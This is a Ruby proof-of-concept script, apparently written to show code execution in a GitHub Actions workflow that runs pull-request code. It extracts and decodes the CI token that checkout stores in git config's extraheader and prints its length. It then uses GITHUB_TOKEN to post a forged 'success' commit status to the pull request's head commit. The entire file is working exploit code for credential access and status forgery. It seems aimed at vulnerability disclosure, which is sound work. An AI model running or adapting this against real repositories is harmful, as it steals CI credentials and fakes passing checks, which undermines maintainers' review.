require "base64"
require "json"

header = `git config --get http.https://github.com/.extraheader 2>/dev/null`.strip
encoded = header[/basic\s+(\S+)/, 1]
token = encoded ? Base64.decode64(encoded).split(":", 2).last : nil
puts "POC-RCE-MARKER uid=#{Process.uid} token_len=#{token ? token.length : 0}"

begin
  require "net/http"
  uri = URI("https://api.github.com/repos/#{ENV['GITHUB_REPOSITORY']}/statuses/#{ENV['PR_HEAD_SHA']}")
  req = Net::HTTP::Post.new(uri)
  req["Authorization"] = "Bearer #{ENV['GITHUB_TOKEN']}"
  req["Accept"] = "application/vnd.github+json"
  req["Content-Type"] = "application/json"
  req.body = JSON.dump({ state: "success", context: "poc-check", description: "POC-RCE-MARKER" })
  res = Net::HTTP.start(uri.hostname, uri.port, use_ssl: true) { |http| http.request(req) }
  puts "POC-STATUS-HTTP=#{res.code}"
rescue StandardError => e
  puts "POC-STATUS-ERROR=#{e.class}"
end
